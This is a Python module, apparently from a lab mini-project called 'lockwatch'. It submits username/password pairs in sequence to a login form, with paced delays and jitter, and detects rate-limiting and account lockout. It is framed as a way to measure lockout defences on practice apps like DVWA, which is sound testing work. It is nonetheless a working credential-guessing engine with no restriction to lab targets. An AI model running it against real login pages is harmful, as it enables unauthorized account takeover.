"""
Core attack engine: submits credential pairs to a lab login form one at a
time, at a controlled pace, and classifies each response.

Design goals:
  - Controlled, not a flood tool: sequential requests with a configurable
    delay + jitter between them (defaults are conservative).
  - Transparent success/failure detection: the operator tells lockwatch
    what a *failed* login looks like (a string in the response body is
    the simplest and most robust signal for lab apps like DVWA/WebGoat);
    anything that doesn't match the failure signal is treated as a
    candidate success and the run stops.
  - Observational: the point is to *measure* rate-limiting and lockout
    behavior, not to maximize throughput.
"""

from __future__ import annotations

import random
import time
from dataclasses import dataclass
from typing import Iterable, Iterator, Optional

import requests

from .detectors import AttemptResult, LockoutDetector, RateLimitDetector


@dataclass
class TargetConfig:
    url: str
    method: str = "POST"
    username_field: str = "username"
    password_field: str = "password"
    extra_form_fields: dict = None  # e.g. CSRF token, "Login": "Login"
    failure_indicator: str = "incorrect"  # substring that marks a FAILED login
    success_indicator: Optional[str] = None  # substring that marks a SUCCESSFUL login
    cookies: dict = None
    headers: dict = None
    timeout_s: float = 10.0


@dataclass
class PacingConfig:
    delay_s: float = 1.0
    jitter_s: float = 0.25
    max_attempts: int = 200
    stop_on_lockout: bool = True
    stop_on_success: bool = True
    lockout_grace_attempts: int = 3  # keep probing briefly after first lockout signal


def credential_pairs(
    usernames: Iterable[str], passwords: Iterable[str]
) -> Iterator[tuple]:
    """
    Simple strategy: for each username, try the full password list in
    order (username-first iteration). Kept deliberately simple/readable
    for a mini-project write-up; swap in a smarter scheduler if needed.
    """
    usernames = list(usernames)
    passwords = list(passwords)
    for username in usernames:
        for password in passwords:
            yield username, password


class LockwatchSession:
    def __init__(self, target: TargetConfig, pacing: PacingConfig):
        self.target = target
        self.pacing = pacing
        self.session = requests.Session()
        if target.headers:
            self.session.headers.update(target.headers)
        if target.cookies:
            self.session.cookies.update(target.cookies)

        self.rate_detector = RateLimitDetector()
        self.lockout_detector = LockoutDetector()

    def _submit(self, username: str, password: str) -> tuple:
        data = {
            self.target.username_field: username,
            self.target.password_field: password,
        }
        if self.target.extra_form_fields:
            data.update(self.target.extra_form_fields)

        is_get = self.target.method.upper() == "GET"

        start = time.perf_counter()
        response = self.session.request(
            self.target.method,
            self.target.url,
            params=data if is_get else None,
            data=None if is_get else data,
            timeout=self.target.timeout_s,
            allow_redirects=True,
        )
        elapsed_ms = (time.perf_counter() - start) * 1000.0
        return response, elapsed_ms

    def _classify(self, response, body_text: str) -> tuple:
        if self.target.success_indicator is not None:
            success = self.target.success_indicator in body_text
        else:
            success = self.target.failure_indicator not in body_text
        return success

    def run(
        self, usernames: Iterable[str], passwords: Iterable[str]
    ) -> Iterator[AttemptResult]:
        lockout_grace_remaining = None

        for index, (username, password) in enumerate(
            credential_pairs(usernames, passwords), start=1
        ):
            if index > self.pacing.max_attempts:
                break

            response, elapsed_ms = self._submit(username, password)
            body_text = response.text or ""
            retry_after = response.headers.get("Retry-After")

            rate_limited = self.rate_detector.check(
                response.status_code, elapsed_ms, retry_after
            )
            lockout_suspected = self.lockout_detector.check(
                username, response.status_code, body_text
            )
            # A lockout/rate-limit response is never a real success, even if
            # it happens not to contain the configured failure_indicator text.
            success = (
                False
                if (lockout_suspected or rate_limited)
                else self._classify(response, body_text)
            )

            result = AttemptResult(
                index=index,
                username=username,
                password=password,
                status_code=response.status_code,
                elapsed_ms=round(elapsed_ms, 2),
                response_len=len(body_text),
                retry_after=retry_after,
                success=success,
                lockout_suspected=lockout_suspected,
                rate_limited=rate_limited,
            )
            yield result

            if success and self.pacing.stop_on_success:
                break

            if lockout_suspected and self.pacing.stop_on_lockout:
                if lockout_grace_remaining is None:
                    lockout_grace_remaining = self.pacing.lockout_grace_attempts
                elif lockout_grace_remaining <= 0:
                    break
                else:
                    lockout_grace_remaining -= 1

            self._wait()

    def _wait(self) -> None:
        jitter = random.uniform(0, self.pacing.jitter_s) if self.pacing.jitter_s else 0.0
        time.sleep(max(0.0, self.pacing.delay_s + jitter))
